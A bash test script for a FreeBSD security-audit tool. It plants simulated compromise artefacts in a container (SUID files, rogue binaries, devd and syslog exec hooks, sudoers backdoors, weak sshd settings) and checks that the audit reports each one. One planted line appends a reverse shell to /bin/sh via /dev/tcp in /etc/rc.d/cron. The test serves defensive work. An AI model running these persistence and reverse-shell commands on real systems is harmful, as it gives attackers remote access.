#!/usr/bin/env bash
# freebsd/full-audit.sh from start to end on a stand-in FreeBSD: what is planted must be named in the findings, and a stock
# file must not. First with base from distribution sets and a stock tree, then with base from packages and none.
# Runs as root in a container.
set -u
REPO=$(cd "$(dirname "$0")/../.." && pwd)
# shellcheck source=fake-freebsd.inc
. "$REPO/tests/sh/fake-freebsd.inc"
cd "$REPO/freebsd" || exit 1
W=$(mktemp -d /root/cp-qa.XXXXXX)
printf '#!/bin/bash\nf=/etc/ssh/sshd_config\ngrep -q ^OldOption $f && { echo "$f: line 3: Bad configuration option: OldOption" >&2; exit 255; }\n[[ $1 == -T ]] && awk '"'"'!/^[ \\t]*#/ && NF>1 { print }'"'"' $f\nexit 0\n' >/sbin/sshd; chmod 755 /sbin/sshd; [[ -L /sbin ]] || cp /sbin/sshd /usr/sbin/sshd
useradd -m -u 1501 -s /bin/sh anna; useradd -m -s /bin/sh wren
printf 'anna:*:1501:1501::0:0:Anna:/home/anna:/bin/sh\nwren:*:1502:1502::0:0:W:/home/wren:/bin/sh\n' >>/etc/master.passwd
chmod 1777 /tmp /var/tmp; rcd cron sshd; mkdir -p /usr/share/skel /etc/periodic/security /etc/pam.d
printf 'PATH=/bin:/usr/bin; export PATH\n' | tee /usr/share/skel/dot.profile >/root/.profile
printf '#!/bin/sh\n' >/usr/share/misc/stock.sh; chmod 755 /usr/share/misc/stock.sh; mkdir -p /usr/share/misc
printf 'SHELL=/bin/sh\n0 * * * * root newsyslog\n' >/etc/crontab; printf '#!/bin/sh\n' >/etc/periodic/daily/100.clean; chmod 755 /etc/periodic/daily/100.clean
printf 'auth required pam_unix.so\n' >/etc/pam.d/sshd; mv /etc/rc.local /root/ 2>/dev/null
printf 'default:\\\n\t:passwd_format=sha512:\n' >/etc/login.conf
D=$(( $(date +%s) - 5 * 86400 )); printf 'x' >/bin/freebsd-version; touch -d "@$D" /bin/freebsd-version   # base is five days old
mkdir -p /var/db/etcupdate/current; cp -a /etc /var/db/etcupdate/current/
find / -xdev \( -path /proc -o -path /sys -o -path /tmp -o -path /root -o -path /bin/sh -o -path "$REPO" \) -prune -o -type f -print >/tmp/.pkgfiles
grep -v '^/usr/share/misc/stock.sh$' /tmp/.pkgfiles >/tmp/.p2; mv /tmp/.p2 /tmp/.pkgfiles; touch -d "@$D" /usr/share/misc/stock.sh
for f in /bin/freebsd-version /usr/bin/freebsd-version /usr/share/misc/stock.sh; do echo "$D $f"; done >/tmp/.ctime
{ printf 'AUTHORIZED_ADMINS=(wren)\nAUTHORIZED_USERS=(anna)\nCURRENT_USER="wren"\nREQUIRED_SERVICES=(sshd)\nFORENSICS_DONE="no"\n'; } >config.conf
printf 'sshd_enable="YES"\ncron_enable="YES"\n' >/etc/rc.conf; touch /tmp/.svc/sshd /tmp/.svc/cron

# ---------- what is planted ----------
mkdir -p /var/db/.x /usr/local/etc/devd /usr/local/etc/syslog.d /home/anna/.cache/x /etc/rc.conf.d/cron /var/mail /usr/local/www /etc/ssh/keys /var/log/nginx
cp /bin/true /usr/local/bin/rootsh; chmod 4755 /usr/local/bin/rootsh
for p in /usr/share/misc/agentA /var/db/.x/agentB /usr/lib/agentC /etc/agentD /boot/agentE /home/anna/.cache/x/agentF /srv/agentG /usr/share/misc/agentH; do cp /bin/true $p; chmod 755 $p; done
touch -d "@$D" /usr/share/misc/agentH   # an old date, as "touch -r" gives it; its change time is now
for p in /usr/share/misc/song1.mp3 /var/db/song2.mp3 /home/anna/.cache/song3.mp3; do head -c 60000 /dev/urandom >$p; done
printf 'notify 10 { match "system" "IFNET";\n action "/usr/share/misc/agentA";\n};\n' >/usr/local/etc/devd/net.conf
printf '*.*\t|exec /usr/share/misc/agentA\n' >/usr/local/etc/syslog.d/x.conf
printf 'cron_flags="-s"\n/usr/share/misc/agentA &\n' >/etc/rc.conf.d/cron/local
printf '/usr/share/misc/agentA -q &\n' >>/root/.profile
cat >/var/log/auth.log <<'E'
Dec 20 10:00:00 bsd sshd-session[123]: Accepted password for mallory from 203.0.113.5 port 5 ssh2
Dec 20 10:01:00 bsd sshd-session[124]: Accepted publickey for root from 203.0.113.5 port 6 ssh2
E
printf '2025-12-20 10:00:00 [mallory:useradd] svcbak(1009):svcbak(1009):User &:/home/svcbak:/bin/sh\n' >/var/log/userlog
printf '203.0.113.77 - - [20/Dec/2025:10:00:00 +0000] "GET /shell.php?c=id HTTP/1.1" 200 5\n' >/var/log/nginx/access.log
printf 'From x Sat Dec 20\nFrom: x@example.invalid\nSubject: hello\n\nmeet at the old pier\n' >/var/mail/anna
printf 'root ALL=(ALL) ALL\n#1501 ALL=(ALL:ALL) NOPASSWD: ALL\n#1502 ALL=(ALL) ALL\n@include /usr/local/etc/extra.rules\n' >/usr/local/etc/sudoers; echo 'mallory ALL=(ALL) ALL' >/usr/local/etc/extra.rules; chmod 440 /usr/local/etc/sudoers /usr/local/etc/extra.rules
echo 'ssh-ed25519 AAAA ca@x' | tee /etc/ssh/ca.pub >/etc/ssh/keys/root
printf 'PermitRootLogin yes\nPermitEmptyPasswords yes\nTrustedUserCAKeys /etc/ssh/ca.pub\nAuthorizedKeysFile .ssh/authorized_keys /etc/ssh/keys/%%u\nForceCommand /usr/share/misc/forced\n' >/etc/ssh/sshd_config
mkdir -p /jails/www/bin /jails/www/usr/bin /jails/www/usr/local/sbin /jails/www/var/tmp   # a jail with a daemon of its own
for p in bin/freebsd-version usr/bin/su usr/bin/rootjail usr/local/sbin/wwwd var/tmp/agentJ; do cp /bin/true /jails/www/$p; chmod 755 /jails/www/$p; done; chmod 4755 /jails/www/usr/bin/su /jails/www/usr/bin/rootjail
sleep 300 & S1=$!; sleep 300 & S2=$!; sleep 300 & S3=$!; sleep 300 & S4=$!
cat >/tmp/.ps <<E
0 0 0 root [kernel]
1 0 0 root /sbin/init
2 0 0 root [clock]
$S1 1 0 root beaconproc -i 60
$S2 1 0 root perl /var/db/.x/agentB
$S3 1 1 root /usr/local/sbin/wwwd
$S4 1 0 root wwwd: worker process
$$ 1 0 root bash test
E
printf '1 /sbin/init\n%s /usr/bin/perl\n%s /bin/bash\n%s /jails/www/usr/local/sbin/wwwd\n' $S2 $$ $S3 >/tmp/.exe
for i in $(seq 1 100); do echo x >/usr/local/www/p$i.txt; done; touch -d '+1 minute' /usr/local/www/p*.txt
printf '/dev/ada0p2 / ufs rw 1 1\n/dev/ada0p1 /boot/efi msdosfs rw 2 2\n' >/tmp/.mountp

audit() { rm -f /root/cp-full-audit-*; timeout 100 bash ./full-audit.sh --no-net >"$W/$1" 2>"$W/$1.err" </dev/null; echo $?; }
P() { grep -E "\[P$2\]" "$W/$1" | grep -cE -- "$3"; }      # RUN PRIORITY REGEX -> findings that match
some() { (( $(P "$@") > 0 )) && echo yes || echo no; }
eq "the run ends" 0 "$(audit a)"
eq "no shell error" "" "$(grep -vE '^$' "$W/a.err" | head -5)"
eq "SUID program" yes "$(some a 1 'suid file from no package and not base: /usr/local/bin/rootsh \(4755')"
eq "/tmp has its sticky bit" 0 "$(P a 2 'sticky bit: (/tmp|/var/tmp) ')"
for x in A:1:/usr/share/misc B:1:/var/db/.x D:1:/etc E:1:/boot G:2:/srv H:1:/usr/share/misc; do IFS=: read -r n pr d <<<"$x"; eq "program $d/agent$n" yes "$(some a "$pr" "program from no package.*: $d/agent$n ")"; done
eq "program in /usr/lib" yes "$(some a 2 'base directory newer than the base system.*: /usr/lib/agentC')"
eq "program in a cache folder" yes "$(some a 2 'cache folder: /home/anna/.cache/x/agentF')"
eq "a stock script of /usr/share is not named" 0 "$(P a '[123]' 'misc/stock\.sh')"
for f in /usr/share/misc/song1 /var/db/song2 /home/anna/.cache/song3; do eq "media $f" yes "$(some a 1 "media file .*: $f\.mp3")"; done
eq "a system file is flagged although 100 newer files exist" yes "$(some a 2 'changed after the install, from no package: /usr/local/etc/devd/net\.conf')"
eq "it says how many are not shown" 1 "$(grep -cE 'and [0-9]+ older ones, named in the log' "$W/a")"
eq "devd action" yes "$(some a 1 'devd/net\.conf starts /usr/share/misc/agentA')"
eq "syslog pipe" yes "$(some a 1 'syslog\.d/x\.conf starts /usr/share/misc/agentA')"
eq "rc.conf.d/<service>/ file" yes "$(some a 1 'rc\.conf\.d/cron/local runs a command as root.*agentA')"
eq "plain settings are no commands" 0 "$(P a 1 '/etc/rc\.conf runs a command')"
eq "start-up file" yes "$(some a 2 '/root/\.profile runs /usr/share/misc/agentA')"
eq "accepted login of a stranger" yes "$(some a 2 'account not in the README: mallory')"; eq "root over SSH" yes "$(some a 2 'root logged in over SSH')"
eq "account log" yes "$(grep -q 'useradd\] svcbak' "$W/a" && echo yes)"
eq "web shell request" yes "$(some a 2 'web request.*nginx/access\.log, from: 203\.0\.113\.77')"
eq "mail" yes "$(grep -q 'meet at the old pier' "$W/a" && echo yes)"
eq "sudo rule for a user id" yes "$(some a 1 'no-password rule: #1501 .*1501 is anna')"
eq "the administrator's own rule by id" 0 "$(P a 1 '1502 is wren')"
eq "rule in an included file" yes "$(some a 1 'extra\.rules: rule for non-administrator mallory')"; eq "the included file" yes "$(some a 2 'also from /usr/local/etc/extra\.rules')"
eq "CA key" yes "$(some a 1 'TrustedUserCAKeys /etc/ssh/ca\.pub')"; eq "ForceCommand" yes "$(some a 2 'ForceCommand /usr/share/misc/forced')"
eq "second key file" yes "$(some a 2 'AuthorizedKeysFile also names /etc/ssh/keys')"; eq "its key" yes "$(some a 2 '/etc/ssh/keys/root holds 1 key')"
eq "process without a file" yes "$(some a 1 'program file is gone: pid [0-9]+ beaconproc')"; eq "process that runs a hidden script" yes "$(some a 1 'process runs /var/db/\.x/agentB')"
eq "a jail: its programs, its su and its daemon are no findings" "0 0 0" "$(P a '[12]' '/jails/www/(bin|usr/local)/') $(P a '[12]' '/jails/www/usr/bin/su ') $(P a '[123]' 'process runs .*wwwd')"
eq "a jail: named once, with what stands out in it" "1 yes yes" "$(P a 3 'another system .*is kept in /jails/www:') $(some a 1 '/jails/www/usr/bin/rootjail') $(some a 1 'temp or hidden place .*/jails/www/var/tmp/agentJ')"
eq "a daemon that writes its own title" "0 1" "$(P a 1 'wwwd: worker') $(P a 2 'replaced .*or deleted while it ran: wwwd: worker')"
eq "init is listed, not flagged; kernel processes are left out" "1 0 0" "$(grep -c 'pid 1 parent 0 .*/sbin/init' "$W/a") $(P a '[123]' '/sbin/init') $(grep -c '\[clock\]' "$W/a")"
eq "mounts left out are named" 1 "$(grep -c 'these mounts: /boot/efi (msdosfs)' "$W/a")"
eq "nothing failed" 1 "$(grep -c 'no section failed' "$W/a")"

# ---------- base from packages, no stock tree, an sshd_config that does not load ----------
rm -rf /var/db/etcupdate /usr/local/www/p*; echo /bin/sh >>/tmp/.pkgfiles; echo FreeBSD-runtime >>/tmp/.pkgs
echo '/bin/sh -i >& /dev/tcp/203.0.113.5/99' >>/etc/rc.d/cron; echo 'auth sufficient pam_permit.so' >>/etc/pam.d/sshd; echo x >>/etc/periodic/daily/100.clean; echo '# x' >>/etc/crontab
printf 'FreeBSD-rc-15.0: checksum mismatch for /etc/rc.d/cron\nFreeBSD-runtime-15.0: checksum mismatch for /etc/pam.d/sshd\nFreeBSD-periodic-15.0: checksum mismatch for /etc/periodic/daily/100.clean\nFreeBSD-cron-15.0: checksum mismatch for /etc/crontab\nFreeBSD-runtime-15.0: checksum mismatch for /etc/master.passwd\n' >/tmp/.pkgcheck
printf 'PermitRootLogin yes\nPermitEmptyPasswords yes\nOldOption yes\nMatch User x\n  X11Forwarding yes\n' >/etc/ssh/sshd_config
eq "pkgbase: the run ends" 0 "$(audit b)"
eq "pkgbase: no shell error" "" "$(grep -vE '^$' "$W/b.err" | head -5)"
for f in rc.d/cron pam.d/sshd periodic/daily/100.clean crontab; do eq "pkgbase: /etc/$f was edited" yes "$(some b 1 "differs from its package: /etc/$f")"; done
eq "pkgbase: the account file is no finding" 0 "$(P b '[123]' 'package: /etc/master\.passwd')"
eq "pkgbase: rc.d script" yes "$(some b 1 'stock rc.d script was edited: /etc/rc\.d/cron')"; eq "pkgbase: its line" yes "$(some b 1 '/etc/rc\.d/cron contains: .*dev/tcp')"
eq "pkgbase: the missing comparison is in the summary" 1 "$(sed -n '/SKIPPED:$/,$p' "$W/b" | grep -c 'etcupdate/current is missing')"
eq "bad sshd_config: said" yes "$(some b 1 'sshd_config does not load.*OldOption')"; eq "bad sshd_config: in the summary" 1 "$(sed -n '/sections that FAILED/,$p' "$W/b" | grep -c 'sshd -T:')"
eq "bad sshd_config: judged by its text" "yes yes 0" "$(some b 1 'PermitRootLogin yes') $(some b 1 'PermitEmptyPasswords yes') $(P b 2 'X11Forwarding yes')"
eq "the audit changed nothing" 3 "$(grep -c . /etc/rc.conf.d/cron/local /etc/rc.conf | awk -F: '{n += $2} END {print n - 1}')"
kill "$S1" "$S2" "$S3" "$S4" 2>/dev/null
echo "bsd-full-audit: $pass passed, $fail failed"
(( fail == 0 ))
